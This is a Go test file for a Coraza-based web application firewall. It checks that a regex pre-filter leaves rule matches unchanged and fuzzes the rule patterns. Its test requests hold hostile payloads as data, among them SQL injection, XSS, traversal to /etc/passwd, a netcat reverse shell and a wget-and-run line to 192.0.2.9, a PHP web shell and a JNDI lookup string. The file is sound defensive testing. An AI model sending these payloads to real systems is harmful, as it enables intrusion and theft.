package services

import (
	"fmt"
	"io/fs"
	"maps"
	"math/rand/v2"
	"regexp"
	"regexp/syntax"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"unicode"
	"unicode/utf8"

	coreruleset "github.com/corazawaf/coraza-coreruleset/crs/v4"
	"github.com/corazawaf/coraza/v3"
	"github.com/corazawaf/coraza/v3/experimental/plugins/plugintypes"

	"ostiole/internal/model"
)

const wafPreFilterOn = "SecRxPreFilter On\n"

// Coraza reads SecRxPreFilter as it compiles an @rx, so a rule in front of it
// would go without.
func TestThePreFilterIsSetBeforeAnyRule(t *testing.T) {
	t.Parallel()
	d := wafDirectives("/x", model.WAFProfile{}, "s")
	at := strings.Index(d, wafPreFilterOn)
	if at < 0 {
		t.Fatal("the pre-filter is not on")
	}
	for _, rule := range []string{"Include ", "SecRule ", "SecAction "} {
		if first := strings.Index(d, rule); first >= 0 && first < at {
			t.Errorf("%sstands before the pre-filter", rule)
		}
	}
}

// The pre-filter may only save time: with it off the same rules match, on the
// same variables and values, with the same message and log data.
func TestThePreFilterChangesNoMatch(t *testing.T) {
	t.Parallel()
	const form = "application/x-www-form-urlencoded"
	type request struct {
		name, method, uri, contentType, body, response string
		attack                                         bool
	}
	requests := []request{
		{name: "page", uri: "/web/index.html?limit=24&sort=DateCreated&search=night+sky", response: "<html><body><p>Hello there</p></body></html>"},
		{name: "json", method: "POST", uri: "/api/items", contentType: "application/json", body: `{"name":"Union station","ids":[1,2],"note":"select a plan, it's better"}`, response: `{"ok":true}`},
		{name: "form", method: "POST", uri: "/submit", contentType: form, body: "text=Order+by+date%2C+then+update&caf%C3%A9=%E2%82%AC5"},
		{name: "sql", uri: "/items?id=1%27+UNION+SELECT+username,password+FROM+users--+", attack: true},
		{name: "sql, mixed case", uri: "/items?id=1%27+uNiOn+aLl+SeLeCt+NULL,sLeEp(5)%23", attack: true},
		{name: "sql beside non-ASCII", uri: "/items?id=%C3%A9%C5%BF%E2%84%AA%FF%27+or+1=1+union+select+1--", attack: true},
		{name: "sql in json", method: "POST", uri: "/api", contentType: "application/json", body: `{"a":{"b":"1' or '1'='1' /* x */"}}`, attack: true},
		{name: "script", uri: "/?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", attack: true},
		{name: "script handler", method: "POST", uri: "/c", contentType: form, body: "c=%3CIMG+SRC%3Dx+oNeRrOr%3D%22javascript%3Aalert(1)%22%3E", attack: true},
		{name: "traversal", uri: "/get?file=../../../../etc/passwd", attack: true},
		{name: "shell", uri: "/ping?h=127.0.0.1%3Bcat%20/etc/shadow%7Cnc+-e+/bin/sh+192.0.2.9+99", attack: true},
		{name: "shell over lines", method: "POST", uri: "/ping", contentType: form, body: "h=a%0Awget+http://192.0.2.9/x.sh%0Ash+x.sh", attack: true},
		{name: "php", method: "POST", uri: "/x.php", contentType: form, body: "a=%3C%3Fphp+system(%24_GET%5B%27c%27%5D)%3B%3F%3E&b=php://filter/convert.base64-encode/resource=x", attack: true},
		{name: "java", uri: "/?x=%24%7Bjndi:ldap://192.0.2.9/a%7D&y=java.lang.Runtime", attack: true},
		{name: "template", uri: "/?x=%7B%7B7*7%7D%7D&__proto__%5Ba%5D=require(%27child_process%27)", attack: true},
		{name: "splitting", uri: "/?r=a%0D%0ASet-Cookie:%20x=1%0D%0A%0D%0A%3Chtml%3E", attack: true},
		{name: "xml", method: "POST", uri: "/x", contentType: "text/xml", body: `<a><b>&lt;script&gt;alert(1)&lt;/script&gt;</b></a>`, attack: true},
		{name: "leak", uri: "/", response: "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version", attack: true},
	}
	run := func(waf coraza.WAF, q request) (string, int) {
		tx := waf.NewTransaction()
		defer func() { _ = tx.Close() }()
		tx.ProcessConnection("192.0.2.7", 40000, "", 0)
		method := q.method
		if method == "" {
			method = "GET"
		}
		tx.ProcessURI(q.uri, method, "HTTP/1.1")
		tx.AddRequestHeader("Host", "app.example.com")
		tx.AddRequestHeader("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) Firefox/146.0")
		tx.AddRequestHeader("Accept", "*/*")
		if q.contentType != "" {
			tx.AddRequestHeader("Content-Type", q.contentType)
			tx.AddRequestHeader("Content-Length", fmt.Sprint(len(q.body)))
		}
		tx.ProcessRequestHeaders()
		if _, _, err := tx.WriteRequestBody([]byte(q.body)); err != nil {
			t.Error(err)
		}
		if _, err := tx.ProcessRequestBody(); err != nil {
			t.Error(err)
		}
		tx.AddResponseHeader("Content-Type", "text/html")
		tx.ProcessResponseHeaders(200, "HTTP/1.1")
		if _, _, err := tx.WriteResponseBody([]byte(q.response)); err != nil {
			t.Error(err)
		}
		if _, err := tx.ProcessResponseBody(); err != nil {
			t.Error(err)
		}
		var b strings.Builder
		attacks := 0
		for _, mr := range tx.MatchedRules() {
			if id := mr.Rule().ID(); id >= 930000 && id < 980000 && mr.Message() != "" {
				attacks++
			}
			fmt.Fprintf(&b, "%d %q %q\n", mr.Rule().ID(), mr.Message(), mr.Data())
			for _, d := range mr.MatchedDatas() {
				fmt.Fprintf(&b, "  %s:%q=%q %q %q\n", d.Variable().Name(), d.Key(), d.Value(), d.Message(), d.Data())
			}
		}
		return b.String(), attacks
	}
	for _, paranoia := range []int{1, 4} {
		t.Run(fmt.Sprintf("paranoia %d", paranoia), func(t *testing.T) {
			t.Parallel()
			d := wafDirectives("/x", model.WAFProfile{Mode: "detect", Paranoia: paranoia, InspectResponses: true}, "s")
			if strings.Count(d, wafPreFilterOn) != 1 {
				t.Fatal("the pre-filter is not set once")
			}
			// The log format is ostiole-proxy's own.
			d = strings.Replace(d, "SecAuditLogFormat ostiole\n", "", 1)
			d = strings.Replace(d, "SecAuditEngine RelevantOnly\n", "SecAuditEngine Off\n", 1)
			load := func(directives string) coraza.WAF {
				waf, err := coraza.NewWAF(coraza.NewWAFConfig().WithRootFS(coreruleset.FS).WithDirectives(directives))
				if err != nil {
					t.Fatal(err)
				}
				return waf
			}
			on, off := load(d), load(strings.Replace(d, wafPreFilterOn, "SecRxPreFilter Off\n", 1))
			for _, q := range requests {
				want, attacks := run(off, q)
				if q.attack && attacks == 0 {
					t.Errorf("%s: no attack rule matches", q.name)
				}
				if got, _ := run(on, q); got != want {
					t.Errorf("%s: with the pre-filter\n%swithout\n%s", q.name, got, want)
				}
			}
		})
	}
}

// proxyPatterns returns the pattern of every @rx a proxy can load: the Core
// Rule Set's, the application sets' and the rendered rules'.
func proxyPatterns(t *testing.T) []string {
	t.Helper()
	block := model.AICrawlers{Training: "block", Search: "block", Assistants: "block"}
	exclusions := []model.WAFExclusion{{Rule: "942100", Path: "/a.b/(c)"}, {Rule: "942100", Path: "/d", Target: "ARGS:e"}}
	sources := []string{
		wafDirectives("/x", model.WAFProfile{Applications: model.WAFApplications, InspectResponses: true, AICrawlers: block, Exclusions: exclusions}, "s"),
		wafDirectives("/x", model.WAFProfile{RefuseMultipart: true, PassLargeBodies: true}, "s"),
	}
	for _, set := range crsFiles() {
		sources = append(sources, set)
	}
	files, err := fs.Glob(coreruleset.FS, "@owasp_crs/*.conf")
	if err != nil {
		t.Fatal(err)
	}
	for _, file := range append(files, "@crs-setup.conf.example") {
		raw, err := fs.ReadFile(coreruleset.FS, file)
		if err != nil {
			t.Fatal(err)
		}
		sources = append(sources, string(raw))
	}
	comment := regexp.MustCompile(`(?m)^[ \t]*#.*\n`)
	continued := regexp.MustCompile(`\\\n[ \t]*`)
	operator := regexp.MustCompile(`^SecRule[ \t]+(?:"[^"]*"|[^ \t"]+)[ \t]+"((?:[^"\\]|\\.)*)"`)
	seen := map[string]bool{}
	for _, source := range sources {
		source = continued.ReplaceAllString(comment.ReplaceAllString(source, ""), "")
		for line := range strings.Lines(source) {
			line = strings.TrimSpace(line)
			if !strings.HasPrefix(line, "SecRule ") {
				continue
			}
			m := operator.FindStringSubmatch(line)
			if m == nil {
				t.Errorf("no operator read in %.200s", line)
				continue
			}
			op := strings.TrimPrefix(m[1], "!")
			if pattern, ok := strings.CutPrefix(op, "@rx "); ok {
				seen[pattern] = true
			} else if !strings.HasPrefix(op, "@") {
				seen[op] = true
			}
		}
	}
	return slices.Sorted(maps.Keys(seen))
}

// Characters that Coraza's folding, spaces and byte matching treat apart.
var edgeRunes = []rune{'s', 'S', 'k', 'K', 'a', 'Z', '0', '_', '"', '\'', '\n', '\v', ' ', '-', 0, 0x80, 0xe9, 0x17f, 0x212a, 0x130, utf8.RuneError, 0x20ac}

// writeMatch appends a text that re matches, but for what lookarounds such as
// \b want beside it.
func writeMatch(r *rand.Rand, b *strings.Builder, re *syntax.Regexp) {
	switch re.Op {
	case syntax.OpLiteral:
		for _, c := range re.Rune {
			if folded := unicode.SimpleFold(c); re.Flags&syntax.FoldCase != 0 && r.IntN(2) == 0 {
				c = folded
				if r.IntN(8) == 0 {
					c = unicode.SimpleFold(c)
				}
			}
			if c == utf8.RuneError {
				b.WriteByte(0xff) // it matches a lone invalid byte too
				continue
			}
			b.WriteRune(c)
		}
	case syntax.OpCharClass:
		if len(re.Rune) == 0 {
			return
		}
		if c := edgeRunes[r.IntN(len(edgeRunes))]; r.IntN(3) == 0 && inClass(re.Rune, c) {
			b.WriteRune(c)
			return
		}
		i := 2 * r.IntN(len(re.Rune)/2)
		if re.Rune[i] >= utf8.RuneSelf && r.IntN(8) != 0 {
			i = 0
		}
		lo, hi := re.Rune[i], re.Rune[i+1]
		b.WriteRune(lo + rune(r.IntN(int(min(hi-lo, 90))+1)))
	case syntax.OpAnyChar, syntax.OpAnyCharNotNL:
		if r.IntN(4) == 0 {
			b.WriteRune(edgeRunes[r.IntN(len(edgeRunes))])
		} else {
			b.WriteByte(byte(' ' + r.IntN(95)))
		}
	case syntax.OpCapture, syntax.OpConcat:
		for _, sub := range re.Sub {
			writeMatch(r, b, sub)
		}
	case syntax.OpAlternate:
		writeMatch(r, b, re.Sub[r.IntN(len(re.Sub))])
	case syntax.OpStar, syntax.OpPlus, syntax.OpQuest, syntax.OpRepeat:
		n := r.IntN(2)
		switch re.Op {
		case syntax.OpPlus:
			n++
		case syntax.OpRepeat:
			n += re.Min
			if re.Max >= 0 {
				n = min(n, re.Max)
			}
		}
		for range n {
			writeMatch(r, b, re.Sub[0])
		}
	}
}

func inClass(ranges []rune, c rune) bool {
	for i := 0; i < len(ranges); i += 2 {
		if c >= ranges[i] && c <= ranges[i+1] {
			return true
		}
	}
	return false
}

// alter changes a text a little: beside it, in it or in its letters.
func alter(r *rand.Rand, s string) string {
	edge := string(edgeRunes[r.IntN(len(edgeRunes))])
	at := r.IntN(len(s) + 1)
	switch r.IntN(8) {
	case 0:
		return edge + s
	case 1:
		return s + edge
	case 2:
		return "x " + s + " x\xff"
	case 3:
		return s[:at] + edge + s[at:]
	case 4:
		return s[:at] + s[min(at+1, len(s)):]
	case 5:
		return strings.NewReplacer("s", "\u017f", "S", "\u017f", "k", "\u212a", "K", "\u212a").Replace(s)
	case 6:
		return strings.ToUpper(s)
	default:
		return strings.ToLower(s) + "\n"
	}
}

// Every pattern the proxy loads gives the same result and the same TX:0 to 9
// with the pre-filter on as with it off, on texts written to match it. The
// copy in third_party/coraza comes without upstream's tests of the pre-filter.
func TestThePreFilterPassesWhatEachPatternMatches(t *testing.T) {
	t.Parallel()
	patterns := proxyPatterns(t)
	if len(patterns) < 500 {
		t.Fatalf("only %d patterns found", len(patterns))
	}
	loaded := len(patterns)
	// Shapes the pre-filter has to be careful with that no rule has today: a
	// group around ^literal$, (?i) folding outside ASCII, which Coraza leaves
	// to Go beside a \p, and U+FFFD, which an invalid byte matches.
	patterns = append(patterns, `(^Upload$)`, `(?i)(^union$)`, `(?i)\pZ?task`, `(?i)\pZ?(?:mask|kill|sleep)`, `(?i)^\pZ?desk$`,
		`^a\x{fffd}b$`, `(?:qr|a\x{fffd}b)c`)

	var unmatched atomic.Int64
	workers := min(runtime.GOMAXPROCS(0), 8)
	jobs := make(chan string, len(patterns))
	for _, p := range patterns {
		jobs <- p
	}
	close(jobs)
	var wg sync.WaitGroup
	for range workers {
		wg.Go(func() {
			for pattern := range jobs {
				parsed, err := syntax.Parse("(?s)"+pattern, syntax.Perl)
				if err != nil {
					t.Errorf("%s: %v", pattern, err)
					continue
				}
				load := func(preFilter string) (coraza.WAF, error) {
					return coraza.NewWAF(coraza.NewWAFConfig().WithDirectives("SecRuleEngine On\nSecRxPreFilter " + preFilter +
						"\nSecRule ARGS_GET \"@rx " + pattern + "\" \"id:1,phase:1,pass,nolog,capture\"\n"))
				}
				on, err := load("On")
				if err != nil {
					t.Errorf("%s: %v", pattern, err)
					continue
				}
				off, err := load("Off")
				if err != nil {
					t.Errorf("%s: %v", pattern, err)
					continue
				}
				run := func(waf coraza.WAF, value string) (bool, string) {
					tx := waf.NewTransaction()
					defer func() { _ = tx.Close() }()
					tx.AddGetRequestArgument("a", value)
					tx.ProcessRequestHeaders()
					fields := tx.(plugintypes.TransactionState).Variables().TX()
					var b strings.Builder
					for i := range 10 {
						fmt.Fprintf(&b, " %d=%q", i, fields.Get(strconv.Itoa(i)))
					}
					return len(tx.MatchedRules()) > 0, b.String()
				}
				r := rand.New(rand.NewPCG(1, 2))
				matches := 0
			texts:
				for range 24 {
					var b strings.Builder
					writeMatch(r, &b, parsed)
					for _, value := range []string{b.String(), alter(r, b.String())} {
						want, wantFields := run(off, value)
						if want {
							matches++
						}
						if got, gotFields := run(on, value); got != want || gotFields != wantFields {
							t.Errorf("%s\non %q: with the pre-filter %v%s, without %v%s", pattern, value, got, gotFields, want, wantFields)
							break texts
						}
					}
				}
				if matches == 0 {
					unmatched.Add(1)
					t.Logf("no text matches %s", pattern)
				}
			}
		})
	}
	wg.Wait()
	if got := int(unmatched.Load()); got > loaded/20 {
		t.Errorf("no text written for %d of %d patterns matches them", got, loaded)
	}
}
